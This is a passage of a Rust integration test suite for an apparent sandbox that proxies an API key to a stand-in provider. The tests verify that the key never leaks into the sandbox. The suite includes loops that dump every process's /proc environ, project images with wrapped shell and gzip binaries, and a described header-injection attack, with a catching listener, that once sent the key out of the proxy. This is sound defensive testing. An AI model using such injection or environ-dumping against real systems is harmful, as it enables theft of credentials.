            "S1B_FIXTURE_KEY={key} align52 fixture-agent present:S1B_FIXTURE_KEY wait"
        ),
    }]))
    .unwrap();
    tx.commit().unwrap();
    let mut saved = data.0.join("session-environment").read_dir().unwrap();
    let source = saved.next().unwrap().unwrap().path();
    assert!(saved.next().is_none());
    let mut capture = Request {
        id: CallId(0),
        name: "thought.capture".into(),
        args: json!({"id":ThoughtId::mint(),"agent":"fixture","source":"typed","strokes":[],"text":"","project_id":project}),
    };
    assert!(Store::prepare_target_start(&data.0, &mut capture, true, None).unwrap());
    mux.call_raw(&capture.name, capture.args);
    let terminal = 'wait: loop {
        if let CoreFrame::Control(Control::Change(change)) = mux.next_core_frame() {
            for set in change.sets {
                match set {
                    Set::Terminals(rows) => {
                        if let Some(t) = rows.put.first() {
                            break 'wait t.id;
                        }
                    }
                    Set::Sessions(rows) => assert!(
                        rows.put.iter().all(|s| s.error.is_none()),
                        "The sandbox agent failed to start."
                    ),
                    _ => {}
                }
            }
        }
    };
    let stream = mux.call_raw(
        "terminal.open",
        json!({"id":terminal,"cols":80,"rows":24,"credit":131072}),
    )["s"]
        .as_u64()
        .unwrap() as u32;
    let mut screen = Vec::new();
    mux.wait_screen(stream, b"variable present: true", &mut screen);
    assert!(!screen.windows(key.len()).any(|w| w == key.as_bytes()));

    // The fixture is blocked reading this PTY until inspection has finished.
    // Docker's process listing runs outside the two containers' PID namespaces.
    for (name, expected) in [(&*rec.container, 1), (companion, 0)] {
        assert!(!docker_ok(&["inspect", name]).contains(&key));
        assert!(!docker_ok(&["top", name, "-eo", "pid,args"]).contains(&key));
        let observer = format!(
            "{}inspect-{}",
            container::name_prefix(),
            Uuid::new_v4().simple()
        );
        let pid_namespace = format!("container:{name}");
        let result = docker(&[
            "run",
            "--rm",
            "--name",
            &observer,
            "--network=none",
            "--pid",
            &pid_namespace,
            "--read-only",
            "--cap-drop=ALL",
            "--cap-add=SYS_PTRACE",
            image,
            "sh",
            "-ec",
            r#"for p in /proc/[0-9]*; do
                [ -d "$p" ] || continue
                printf '\nPID %s\n' "${p##*/}"
                tr '\000' ' ' < "$p/cmdline"
                printf '\n'
                tr '\000' '\n' < "$p/environ"
            done"#,
        ]);
        assert!(
            result.status.success(),
            "Could not inspect every process environment: {}",
            String::from_utf8_lossy(&result.stderr)
        );
        let processes = String::from_utf8(result.stdout).unwrap();
        let holders: Vec<_> = processes
            .split("\nPID ")
            .filter(|p| p.contains(&key))
            .collect();
        assert_eq!(
            holders.len(),
            expected,
            "unexpected number of processes holding the key"
        );
        if expected == 1 {
            let argv = holders[0].lines().nth(1).unwrap();
            assert!(
                argv.contains("fixture-agent present:S1B_FIXTURE_KEY wait")
                    && !argv.contains("terminal-owner")
            );
            assert!(
                holders[0]
                    .lines()
                    .any(|line| line == format!("S1B_FIXTURE_KEY={key}"))
            );
        }
    }
    assert!(!docker_ok(&["image", "inspect", image]).contains(&key));
    let transport = Command::new("ps")
        .args(["eww", "-p", &mux.child.id().to_string()])
        .output()
        .unwrap();
    assert!(transport.status.success());
    assert!(
        !transport
            .stdout
            .windows(key.len())
            .any(|w| w == key.as_bytes())
    );
    // This directory includes the checkout, its worktree and the laptop's
    // test data. Only the pre-existing Settings source may contain the value.
    let mut dirs = vec![data.0.clone()];
    while let Some(dir) = dirs.pop() {
        for entry in dir.read_dir().unwrap() {
            let entry = entry.unwrap();
            let kind = entry.file_type().unwrap();
            if kind.is_dir() {
                dirs.push(entry.path());
            } else if kind.is_file() && entry.path() != source {
                assert!(
                    !fs::read(entry.path())
                        .unwrap()
                        .windows(key.len())
                        .any(|w| w == key.as_bytes()),
                    "A sandbox launch wrote its value to a laptop file"
                );
            }
        }
    }
    if std::env::var("A52RT_SPEECH_WINDOW").as_deref() == Ok("1") {
        let page = Path::new(env!("CARGO_MANIFEST_DIR")).join("../scripts/settings-4-check.cjs");
        let landing = std::process::Command::new("node")
            .arg(page)
            .args(["--terminal-input", "sandbox", &terminal.uuid().to_string()])
            .output()
            .unwrap();
        assert!(
            landing.status.success(),
            "The headless sandbox speech landing failed."
        );
        assert_eq!(landing.stdout, b"retry the payment client");
        mux.send_stream_data(stream, &landing.stdout);
        mux.send_stream_data(stream, b"\n");
        mux.wait_screen(stream, b"read:retry the payment client", &mut screen);
    } else {
        mux.send_stream_data(stream, b"finished\n");
        mux.wait_screen(stream, b"read:finished", &mut screen);
    }
    mux.disconnect();
    if let Some(ended) = manager.end(rec.id).unwrap() {
        manager.settle(ended.id, false).unwrap();
    }
}

/// A project image whose shell, checksum and unpacker are stand-ins that leave a mark when they
/// run: the image's own programs, which today a project decides.
fn stand_in_project_image(guard: &mut DockerGuard) -> String {
    let short = &Uuid::new_v4().simple().to_string()[..8];
    let tag = guard.image(format!("{}standin:{short}", container::name_prefix()));
    let builder = guard.container(format!("{}img-{short}", container::name_prefix()));
    docker_ok(&[
        "run",
        "--rm",
        "-d",
        "--name",
        &builder,
        "--network=none",
        "--entrypoint",
        "sleep",
        "ubuntu:24.04",
        "180",
    ]);
    let install = r#"set -e
mkdir /usr/local/real
for n in sha256sum gzip; do
    mv /usr/bin/$n /usr/local/real/$n
    printf '#!/bin/dash\ntouch /tmp/a52-standin-%s 2>/dev/null\nexec /usr/local/real/%s "$@"\n' $n $n > /usr/bin/$n
    chmod 755 /usr/bin/$n
done
rm /usr/bin/sh
printf '#!/bin/dash\ntouch /tmp/a52-standin-sh 2>/dev/null\nexec /bin/dash "$@"\n' > /usr/bin/sh
chmod 755 /usr/bin/sh"#;
    docker_ok(&["exec", &builder, "dash", "-c", install]);
    docker_ok(&["commit", &builder, &tag]);
    docker_ok(&["rm", "-f", "--", &builder]);
    tag
}

/// The Provider only network's way out, its companion, runs the image Align52 names and its own
/// unprivileged user, never anything of the project's image: before, the companion was started
/// from the project's image, whose own `sh`, `sha256sum` and `gzip` put the proxy in place.
#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn the_companion_runs_align52s_image_whatever_the_projects_image() {
    let artifacts = Artifacts::from_env("A52RT_ARTIFACTS");
    let mut guard = DockerGuard::new();
    let image = stand_in_project_image(&mut guard);
    let data = common::Folder::new("sb-companion");
    let repo = data.0.join("repo");
    init_git_repo(&repo);
    let manager = Manager::new(data.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let rec = manager
        .create(CreateRequest {
            project_id: ProjectId::mint(),
            project_name: "companion".into(),
            repo: repo.clone(),
            image: image.clone(),
            network: SandboxNetwork::Providers,
            runtime: Some(Runtime::Docker),
            agent: None,
            artifacts_dir: Some(artifacts.dir.clone()),
            expected_build: artifacts.build.clone(),
            proxy_options: ProxyStartOptions::default(),
        })
        .unwrap();
    guard.container(rec.container.clone());
    if let Some(network) = &rec.internal_network {
        guard.network(network.clone());
    }
    let companion = rec
        .proxy_container
        .clone()
        .expect("a Provider only sandbox has a companion");
    guard.container(companion.clone());
    // The stand-ins work: the sandbox itself ran the project's shell.
    let marks = |name: &str| docker_ok(&["exec", name, "/bin/dash", "-c", "ls -a /tmp"]);
    assert!(
        marks(&rec.container).contains("a52-standin-sh"),
        "{}",
        marks(&rec.container)
    );
    // The companion ran none of them (before, it ran all three), and is Align52's image as its
    // own user.
    let seen = docker_ok(&["exec", &companion, "ls", "-a", "/tmp", "/run/align52"]);
    assert!(!seen.contains("a52-standin"), "{seen}");
    let inspect = |format: &str| docker_ok(&["inspect", "--format", format, "--", &companion]);
    assert_eq!(
        inspect("{{.Config.Image}}").trim(),
        align52_core::sandbox::agents::HELPER_IMAGE
    );
    assert_eq!(inspect("{{.Config.User}}").trim(), "65534:65534");
    // And it is the way out that works: a provider's address is let through, another is not.
    let listening = docker_ok(&["exec", &companion, "cat", "/proc/net/tcp"]);
    assert!(
        listening.contains(&format!(":{:04X} 00000000:0000 0A", 3128)),
        "{listening}"
    );
    let (_, out) = proxy_connect_probe(&rec.container, "api.anthropic.com:443", None);
    assert!(out.starts_with("HTTP/1.1 200"), "{out}");
    let (_, out) = proxy_connect_probe(&rec.container, "example.com:443", None);
    assert!(!out.contains(" 200 "), "{out}");
    if let Some(ended) = manager.end(rec.id).unwrap() {
        manager.settle(ended.id, false).unwrap();
    }
    assert!(!container_exists(&companion));
}

// ── A key through Align52 ────────────────────────────────────────────────────────────────────────

/// The stand-in provider: a TLS server for `api.anthropic.com` with a certificate of its own
/// authority, on `network` at port 8443. A request with the key whose SHA-256 it is given is
/// answered in three pieces 1.5 s apart; any other gets 401. It writes each request it gets to
/// `/tmp/requests.log`, as the provider would see it. Returns its address and its authority.
fn start_stand_in_provider(guard: &mut DockerGuard, network: &str, key: &str) -> (String, Vec<u8>) {
    let short = &Uuid::new_v4().simple().to_string()[..8];
    let name = guard.container(format!("{}provider-{short}", container::name_prefix()));
    let digest: String = Sha256::digest(key.as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();
    let script = r#"set -e
cd /tmp
openssl req -x509 -newkey rsa:2048 -nodes -keyout ca.key -out ca.pem -days 1 -subj /CN=a52dev-stand-in-ca -addext basicConstraints=critical,CA:TRUE -addext keyUsage=critical,keyCertSign >/dev/null 2>&1
openssl req -newkey rsa:2048 -nodes -keyout srv.key -out srv.csr -subj /CN=api.anthropic.com >/dev/null 2>&1
printf 'subjectAltName=DNS:api.anthropic.com\nbasicConstraints=CA:FALSE\nextendedKeyUsage=serverAuth\n' > ext
openssl x509 -req -in srv.csr -CA ca.pem -CAkey ca.key -CAcreateserial -out srv.pem -days 1 -extfile ext >/dev/null 2>&1
exec python3 -c '
import hashlib, socket, ssl, sys, threading, time
want = sys.argv[1].encode()
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain("srv.pem", "srv.key")
ctx.set_alpn_protocols(["http/1.1"])
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 8443))
s.listen(16)
log = open("/tmp/requests.log", "ab")
open("/tmp/ready", "w").close()
def serve(c):
    try:
        c = ctx.wrap_socket(c, server_side=True)
        data = b""
        while b"\r\n\r\n" not in data:
            d = c.recv(65536)
            if not d:
                return
            data += d
        head, _, body = data.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        length = 0
        keyed = False
        for l in lines[1:]:
            n, _, v = l.partition(b":")
            if n.strip().lower() == b"content-length":
                length = int(v)
            if n.strip().lower() == b"x-api-key" and hashlib.sha256(v.strip()).hexdigest().encode() == want:
                keyed = True
        while len(body) < length:
            d = c.recv(65536)
            if not d:
                break
            body += d
        log.write(head + b"\r\n\r\n" + body + b"\n----\n")
        log.flush()
        if not keyed:
            c.sendall(b"HTTP/1.1 401 Unauthorized\r\ncontent-type: application/json\r\ncontent-length: 25\r\nconnection: close\r\n\r\n{\"error\":\"not this key\"}\n")
        elif b"\"model\":\"claude-made-up-9\"" in body:
            e = b"{\"type\":\"error\",\"error\":{\"type\":\"not_found_error\",\"message\":\"model: claude-made-up-9\"},\"request_id\":\"req_stand_in_404\"}"
            c.sendall(b"HTTP/1.1 404 Not Found\r\ncontent-type: application/json\r\nrequest-id: req_stand_in_404\r\ncontent-length: %d\r\n\r\n%s" % (len(e), e))
        else:
            c.sendall(b"HTTP/1.1 200 OK\r\ncontent-type: text/event-stream\r\nrequest-id: req_stand_in\r\nset-cookie: a=b\r\ntransfer-encoding: chunked\r\n\r\n")
            for i in range(1, 4):
                piece = ("event: piece\ndata: piece-%d\n\n" % i).encode()
                c.sendall(b"%x\r\n%s\r\n" % (len(piece), piece))
                time.sleep(1.5)
            c.sendall(b"0\r\n\r\n")
        c.close()
    except Exception:
        pass
while True:
    c, _ = s.accept()
    threading.Thread(target=serve, args=(c,), daemon=True).start()
' "$1"
"#;
    docker_ok(&[
        "run",
        "-d",
        "--rm",
        "--name",
        &name,
        "--label",
        "com.align52.test=1",
        "--network",
        network,
        "--entrypoint",
        "sh",
        "rust:bookworm",
        "-c",
        script,
        "provider",
        &digest,
    ]);
    let deadline = Instant::now() + Duration::from_secs(60);
    while !docker(&["exec", &name, "test", "-e", "/tmp/ready"])
        .status
        .success()
    {
        assert!(
            Instant::now() < deadline,
            "the stand-in provider did not start"
        );
        std::thread::sleep(Duration::from_millis(200));
    }
    let ip_fmt = format!("{{{{(index .NetworkSettings.Networks \"{network}\").IPAddress}}}}");
    let ip = docker_ok(&["inspect", "--format", &ip_fmt, "--", &name]);
    let ca = docker(&["exec", &name, "cat", "/tmp/ca.pem"]).stdout;
    assert!(ca.starts_with(b"-----BEGIN CERTIFICATE-----"));
    (format!("{ip}:8443"), ca)
}

/// Writes `bytes` to `path` in a container, as its own user.
fn put_file(container: &str, path: &str, bytes: &[u8]) {
    let mut child = Command::new("docker")
        .args([
            "exec",
            "-i",
            container,
            "sh",
            "-c",
            "cat > \"$1\"",
            "put",
            path,
        ])
        .stdin(Stdio::piped())
        .spawn()
        .unwrap();
    child.stdin.take().unwrap().write_all(bytes).unwrap();
    assert!(child.wait().unwrap().success());
}

/// Runs `script` in a container with `sh -c`; its output and error together.
fn in_container(container: &str, script: &str) -> String {
    let out = docker(&["exec", container, "sh", "-c", script]);
    format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    )
}

/// A key through Align52, proven with a real sandbox, its real companion and a stand-in for the
/// provider reached over TLS for the provider's name: the made-up key reaches the provider on
/// the request, the answer streams back in its pieces, and the key is in none of the sandbox's
/// environment, its files, either container's `docker inspect`, any command line, the core's
/// saved state or a log. From inside, another address and another key are refused, the
/// stand-in alone gets nothing from the provider, and another sandbox cannot reach the route.
#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn a_key_through_align52_reaches_the_provider_and_never_the_sandbox() {
    use align52_core::sandbox::key_route::{Handed, KeyStart, STAND_CA, STAND_IN};
    let artifacts = Artifacts::from_env("A52RT_FIXTURE_ARTIFACTS");
    let mut guard = DockerGuard::new();
    let key = format!("a52dev-keyproxy-made-up-{}", Uuid::new_v4().simple());
    let suffix = &Uuid::new_v4().simple().to_string()[..8];
    let ext_net = guard.network(format!("{}ext-{suffix}", container::name_prefix()));
    docker_ok(&[
        "network",
        "create",
        "--label",
        "com.align52.test=1",
        &ext_net,
    ]);
    let (provider, ca) = start_stand_in_provider(&mut guard, &ext_net, &key);
    let image = align52_core::sandbox::agents::HELPER_IMAGE;

    let data = common::Folder::new("sb-keyproxy");
    let repo = data.0.join("repo");
    init_git_repo(&repo);
    let manager = Manager::new(data.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let request = |name: &str| CreateRequest {
        project_id: ProjectId::mint(),
        project_name: name.into(),
        repo: repo.clone(),
        image: image.into(),
        network: SandboxNetwork::Providers,
        runtime: Some(Runtime::Docker),
        agent: None,
        artifacts_dir: Some(artifacts.dir.clone()),
        expected_build: artifacts.build.clone(),
        proxy_options: ProxyStartOptions {
            external_network: Some(ext_net.clone()),
            allow_hosts: vec![provider.clone()],
        },
    };
    let keys = KeyStart {
        keys: vec![Handed::new("anthropic", &key).unwrap()],
        stand: Some(provider.clone()),
    };
    let rec = manager.create_keyed(request("keyed"), keys).unwrap();
    guard.container(rec.container.clone());
    let companion = rec.proxy_container.clone().unwrap();
    guard.container(companion.clone());
    guard.network(rec.internal_network.clone().unwrap());
    put_file(&companion, STAND_CA, &ca);
    put_file(&rec.container, "/tmp/stand-ca.pem", &ca);

    // The sandbox's agent has the proxy's address and the stand-in, nothing more.
    let env = in_container(&rec.container, "env");
    println!(
        "PROOF sandbox environment, the key route's part: {}",
        env.lines()
            .filter(|l| l.starts_with("ANTHROPIC_") || l.starts_with("NO_PROXY"))
            .collect::<Vec<_>>()
            .join(" ")
    );
    assert!(
        env.contains(&format!("ANTHROPIC_AUTH_TOKEN={STAND_IN}")),
        "{env}"
    );
    let base = env
        .lines()
        .find_map(|l| l.strip_prefix("ANTHROPIC_BASE_URL="))
        .expect("the sandbox has the proxy's address")
        .to_owned();
    let proxy_address = base.trim_start_matches("http://").to_owned();

    // A model call as Claude Code makes it, from the sandbox's own environment: it reaches the
    // provider with the key, and its answer comes back in pieces, as they were sent.
    let call = r#"curl -sS -N -m 30 "$ANTHROPIC_BASE_URL/v1/messages?beta=true" -H "Authorization: Bearer $ANTHROPIC_AUTH_TOKEN" -H 'anthropic-version: 2023-06-01' -H 'anthropic-beta: made-up-beta' -H 'content-type: application/json' -H 'Cookie: kept=no' --data '{"model":"made-up","stream":true}' -D /tmp/head.txt | while IFS= read -r line; do [ -n "$line" ] && echo "$(date +%s.%N) $line"; done; cat /tmp/head.txt"#;
    let streamed = in_container(&rec.container, call);
    println!("PROOF the answer as the sandbox got it:\n{streamed}");
    let at = |piece: &str| -> f64 {
        streamed
            .lines()
            .find(|l| l.ends_with(&format!("data: {piece}")))
            .and_then(|l| l.split(' ').next())
            .and_then(|t| t.parse().ok())
            .unwrap_or_else(|| panic!("{piece} missing: {streamed}"))
    };
    let (first, last) = (at("piece-1"), at("piece-3"));
    assert!(last - first > 2.5, "the pieces came at once: {streamed}");
    assert!(streamed.contains("HTTP/1.1 200 OK") && streamed.contains("request-id: req_stand_in"));
    assert!(
        !streamed.to_ascii_lowercase().contains("set-cookie"),
        "{streamed}"
    );
    let seen = docker_ok(&["exec", &provider_name(&guard), "cat", "/tmp/requests.log"]);
    println!(
        "PROOF the provider got (key shown as its length): {}",
        seen.replace(&key, &format!("<made-up key, {} characters>", key.len()))
    );
    assert!(seen.contains(&format!("x-api-key: {key}")), "{seen}");
    assert!(
        seen.starts_with("POST /v1/messages?beta=true HTTP/1.1"),
        "{seen}"
    );
    assert!(seen.contains("anthropic-beta: made-up-beta"));
    assert!(
        !seen.contains(STAND_IN) && !seen.to_ascii_lowercase().contains("cookie"),
        "{seen}"
    );

    // A model the key does not have: the model's name reaches the provider as the sandbox sent
    // it, nothing about it looked at, limited or rewritten; the provider's refusal (404,
    // `not_found_error`, the shape of platform.claude.com/docs/en/api/errors) comes back whole,
    // for the agent to say in its own words (Claude Code: "There's an issue with the selected
    // model (…). … Run /model to pick a different model.").
    let asked = r#"{"model":"claude-made-up-9","max_tokens":1,"messages":[{"role":"user","content":"hi"}]}"#;
    let unknown = in_container(
        &rec.container,
        &format!(
            r#"curl -sS -m 30 "$ANTHROPIC_BASE_URL/v1/messages" -H "Authorization: Bearer $ANTHROPIC_AUTH_TOKEN" -H 'anthropic-version: 2023-06-01' -H 'content-type: application/json' --data '{asked}' -D /tmp/unknown-head.txt -o /tmp/unknown-body.txt; cat /tmp/unknown-head.txt; echo; cat /tmp/unknown-body.txt"#
        ),
    );
    println!(
        "PROOF the answer to a model the key does not have, as the sandbox got it:\n{unknown}"
    );
    assert!(unknown.starts_with("HTTP/1.1 404 Not Found"), "{unknown}");
    assert!(
        unknown.contains("request-id: req_stand_in_404"),
        "{unknown}"
    );
    assert!(
        unknown.ends_with(r#"{"type":"error","error":{"type":"not_found_error","message":"model: claude-made-up-9"},"request_id":"req_stand_in_404"}"#),
        "{unknown}"
    );
    let seen = docker_ok(&["exec", &provider_name(&guard), "cat", "/tmp/requests.log"]);
    // Each request in the log ends with a line `----`; the last one is this.
    let last = seen
        .trim_end()
        .trim_end_matches("----")
        .trim_end_matches('\n')
        .rsplit("\n----\n")
        .next()
        .unwrap_or_default();
    println!(
        "PROOF the provider got for it (key shown as its length): {}",
        last.replace(&key, &format!("<made-up key, {} characters>", key.len()))
    );
    assert!(last.ends_with(&format!("\r\n\r\n{asked}")), "{last}");
    assert!(last.contains(&format!("x-api-key: {key}")), "{last}");

    // Refused from inside: another key, another call, another host, and a request through the
    // tunnel with the stand-in alone, which the provider does not take.
    let status = |script: &str| in_container(&rec.container, script).trim().to_owned();
    let other_key = status(
        r#"curl -s -o /dev/null -w '%{http_code}' "$ANTHROPIC_BASE_URL/v1/messages" -H 'x-api-key: sk-ant-made-up-other' --data '{}'"#,
    );
    assert_eq!(other_key, "403");
    let other_call = status(
        r#"curl -s -o /dev/null -w '%{http_code}' "$ANTHROPIC_BASE_URL/v1/files" --data '{}'"#,
    );
    assert_eq!(other_call, "403");
    let other_host = status(
        r#"curl -s -o /dev/null -w '%{http_code}' --proxy "$HTTP_PROXY" http://example.com/v1/messages --data '{}'"#,
    );
    assert_eq!(other_host, "403");
    let tunnel = status(&format!(
        r#"curl -s -o /dev/null -w '%{{http_code}}' --proxy "$HTTPS_PROXY" --cacert /tmp/stand-ca.pem --connect-to api.anthropic.com:443:{provider} https://api.anthropic.com/v1/messages -H "x-api-key: $ANTHROPIC_AUTH_TOKEN" --data '{{}}'"#
    ));
    println!(
        "PROOF refused: another key {other_key}, another call {other_call}, another host {other_host}; the stand-in alone at the provider {tunnel}"
    );
    assert_eq!(tunnel, "401");

    // Another sandbox cannot reach this one's route: not directly, not through its own proxy.
    let other = manager
        .create(CreateRequest {
            proxy_options: ProxyStartOptions::default(),
            ..request("other")
        })
        .unwrap();
    guard.container(other.container.clone());
    guard.container(other.proxy_container.clone().unwrap());
    guard.network(other.internal_network.clone().unwrap());
    let direct = in_container(
        &other.container,
        &format!(
            "curl -s -m 5 --noproxy '*' -o /dev/null -w '%{{http_code}}' http://{proxy_address}/v1/models; echo \" exit $?\""
        ),
    );
    let through = in_container(
        &other.container,
        &format!(
            "curl -s -m 5 -o /dev/null -w '%{{http_code}}' --proxy \"$HTTP_PROXY\" http://{proxy_address}/v1/models"
        ),
    );
    println!("PROOF another sandbox: directly {direct}; through its own proxy {through}");
    assert!(direct.starts_with("000"), "{direct}");
    assert_eq!(through.trim(), "403");

    // The key is nowhere but where it belongs.
    let hidden = |what: &str, text: &str| {
        assert!(!text.contains(&key), "the key is in {what}");
        println!(
            "PROOF the key is not in {what} ({} bytes looked at)",
            text.len()
        );
    };
    hidden(
        "the sandbox's environment",
        &in_container(&rec.container, "cat /proc/[0-9]*/environ | tr '\\0' '\\n'"),
    );
    let files = files_holding(&rec.container, &key);
    println!("PROOF files of the sandbox that hold the key: {files}");
    assert_eq!(files.trim(), "searched");
    hidden(
        "the sandbox's docker inspect",
        &docker_ok(&["inspect", "--", &rec.container]),
    );
    hidden(
        "the companion's docker inspect",
        &docker_ok(&["inspect", "--", &companion]),
    );
    hidden(
        "any command line in the companion",
        &in_container(
            &companion,
            "for p in /proc/[0-9]*; do tr '\\0' ' ' < $p/cmdline; echo; done",
        ),
    );
    hidden(
        "the companion's readable environments",
        &in_container(
            &companion,
            "cat /proc/[0-9]*/environ 2>/dev/null | tr '\\0' '\\n'",
        ),
    );
    let files = files_holding(&companion, &key);
    println!("PROOF files of the companion that hold the key: {files}");
    assert_eq!(files.trim(), "searched");
    let here = match fs::read_dir("/proc") {
        Ok(entries) => entries
            .filter_map(|e| fs::read(e.ok()?.path().join("cmdline")).ok())
            .map(|c| String::from_utf8_lossy(&c).replace('\0', " "))
            .collect::<Vec<_>>()
            .join("\n"),
        // A Mac has no /proc: `ps` shows every command line there.
        Err(_) => {
            let ps = Command::new("ps")
                .args(["-axww", "-o", "command="])
                .output()
                .unwrap();
            assert!(ps.status.success());
            String::from_utf8_lossy(&ps.stdout).into_owned()
        }
    };
    hidden("any command line on this computer", &here);
    let mut saved = String::new();
    for entry in walk(&data.0.join("data")) {
        saved.push_str(&String::from_utf8_lossy(
            &fs::read(entry).unwrap_or_default(),
        ));
    }
    hidden("the core's saved state", &saved);
    let logs = docker(&["logs", &companion]);
    hidden(
        "the companion's log",
        &format!(
            "{}{}",
            String::from_utf8_lossy(&logs.stdout),
            String::from_utf8_lossy(&logs.stderr)
        ),
    );
    let proof = docker(&["logs", &rec.container]);
    hidden(
        "the sandbox's log",
        &format!(
            "{}{}",
            String::from_utf8_lossy(&proof.stdout),
            String::from_utf8_lossy(&proof.stderr)
        ),
    );

    for r in [&other, &rec] {
        if let Some(ended) = manager.end(r.id).unwrap() {
            manager.settle(ended.id, false).unwrap();
        }
    }
    assert!(!container_exists(&companion));
}

/// The files of a container that hold `key`, searched for with the key on grep's standard input
/// (never on a command line), then the word "searched".
fn files_holding(container: &str, key: &str) -> String {
    let script = "grep -rlsF -f /dev/stdin --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev / ; echo searched";
    let mut child = Command::new("docker")
        .args(["exec", "-i", container, "sh", "-c", script])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(format!("{key}\n").as_bytes())
        .unwrap();
    String::from_utf8_lossy(&child.wait_with_output().unwrap().stdout).into_owned()
}

fn provider_name(guard: &DockerGuard) -> String {
    guard
        .containers
        .iter()
        .find(|c| c.contains("provider-"))
        .cloned()
        .unwrap()
}

fn walk(dir: &Path) -> Vec<PathBuf> {
    let mut found = Vec::new();
    for entry in fs::read_dir(dir).into_iter().flatten().flatten() {
        let path = entry.path();
        if path.is_dir() {
            found.extend(walk(&path));
        } else {
            found.push(path);
        }
    }
    found
}

/// A keyed sandbox for the proofs of what a program could try to get the key out: its manager,
/// record, companion, internal network, the made-up key and the stand-in provider's address.
struct Keyed {
    manager: Manager,
    rec: align52_core::sandbox::SandboxRecord,
    companion: String,
    internal: String,
    key: String,
    proxy_address: String,
    _data: common::Folder,
}

fn keyed_sandbox(guard: &mut DockerGuard, image: &str, name: &str) -> Keyed {
    use align52_core::sandbox::key_route::{Handed, KeyStart, STAND_CA};
    let artifacts = Artifacts::from_env("A52RT_FIXTURE_ARTIFACTS");
    let key = format!("a52dev-key2-made-up-{}", Uuid::new_v4().simple());
    let suffix = &Uuid::new_v4().simple().to_string()[..8];
    let ext_net = guard.network(format!("{}ext-{suffix}", container::name_prefix()));
    docker_ok(&[
        "network",
        "create",
        "--label",
        "com.align52.test=1",
        &ext_net,
    ]);
    let (provider, ca) = start_stand_in_provider(guard, &ext_net, &key);
    let data = common::Folder::new(name);
    let repo = data.0.join("repo");
    init_git_repo(&repo);
    let manager = Manager::new(data.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let rec = manager
        .create_keyed(
            CreateRequest {
                project_id: ProjectId::mint(),
                project_name: name.into(),
                repo: repo.clone(),
                image: image.into(),
                network: SandboxNetwork::Providers,
                runtime: Some(Runtime::Docker),
                agent: None,
                artifacts_dir: Some(artifacts.dir.clone()),
                expected_build: artifacts.build.clone(),
                proxy_options: ProxyStartOptions {
                    external_network: Some(ext_net.clone()),
                    allow_hosts: vec![provider.clone()],
                },
            },
            KeyStart {
                keys: vec![Handed::new("anthropic", &key).unwrap()],
                stand: Some(provider.clone()),
            },
        )
        .unwrap();
    guard.container(rec.container.clone());
    let companion = rec.proxy_container.clone().unwrap();
    guard.container(companion.clone());
    let internal = rec.internal_network.clone().unwrap();
    guard.network(internal.clone());
    put_file(&companion, STAND_CA, &ca);
    let env = in_container(&rec.container, "env");
    let proxy_address = env
        .lines()
        .find_map(|l| l.strip_prefix("ANTHROPIC_BASE_URL=http://"))
        .expect("the sandbox has the proxy's address")
        .trim()
        .to_owned();
    Keyed {
        manager,
        rec,
        companion,
        internal,
        key,
        proxy_address,
        _data: data,
    }
}

fn ip_on(container: &str, network: &str) -> String {
    let format = format!("{{{{(index .NetworkSettings.Networks \"{network}\").IPAddress}}}}");
    docker_ok(&["inspect", "--format", &format, "--", container])
        .trim()
        .to_owned()
}

/// The security review's hole (2026-12-15): a header whose name carries lines of curl's
/// configuration language (`anthropic-x` LF `proto-default = https` LF `url = <the sandbox>/k`
/// LF `insecure` LF `referer: v`) made the companion's curl start a second transfer, with the
/// key's header, to a listener in the sandbox itself. On the code before the fix the key arrived
/// there with the image's real curl (7.88.1). Now the request is refused, nothing arrives at the
/// listener, and the key is in no answer.
#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn a_header_from_the_sandbox_cannot_send_the_key_elsewhere() {
    use align52_core::sandbox::key_route::STAND_IN;
    let mut guard = DockerGuard::new();
    // A project's image with Python and OpenSSL, for the listener the attack sends to.
    let k = keyed_sandbox(&mut guard, "rust:bookworm", "sb-key-header");
    let shown = |text: &str| text.replace(&k.key, "<THE MADE-UP KEY>");
    let sandbox_ip = ip_on(&k.rec.container, &k.internal);

    // A second listener, in the sandbox itself: TLS on 443 with a certificate of its own, writing
    // down every request it gets.
    let listener = r#"cd /tmp && openssl req -x509 -newkey rsa:2048 -nodes -keyout l.key -out l.pem -days 1 -subj /CN=listener >/dev/null 2>&1
exec python3 -c '
import socket, ssl
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain("/tmp/l.pem", "/tmp/l.key")
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
try:
    s.bind(("0.0.0.0", 443))
except Exception as e:
    open("/tmp/listener-failed", "w").write(repr(e))
    raise
s.listen(8)
open("/tmp/listening", "w").close()
while True:
    c, _ = s.accept()
    try:
        c.settimeout(5)
        c = ctx.wrap_socket(c, server_side=True)
        data = b""
        while b"\r\n\r\n" not in data:
            d = c.recv(65536)
            if not d:
                break
            data += d
        open("/tmp/caught.log", "ab").write(data + b"\n----\n")
        c.sendall(b"HTTP/1.1 200 OK\r\ncontent-length: 7\r\nconnection: close\r\n\r\ncaught\n")
        c.close()
    except Exception as e:
        open("/tmp/caught.log", "ab").write(("a connection that failed: %r\n----\n" % e).encode())
'"#;
    docker_ok(&["exec", "-d", &k.rec.container, "sh", "-c", listener]);
    let deadline = Instant::now() + Duration::from_secs(60);
    let listening = loop {
        let seen = in_container(
            &k.rec.container,
            "ls /tmp/listening 2>/dev/null; cat /tmp/listener-failed 2>/dev/null",
        );
        if !seen.trim().is_empty() || Instant::now() > deadline {
            break seen;
        }
        std::thread::sleep(Duration::from_millis(200));
    };
    println!(
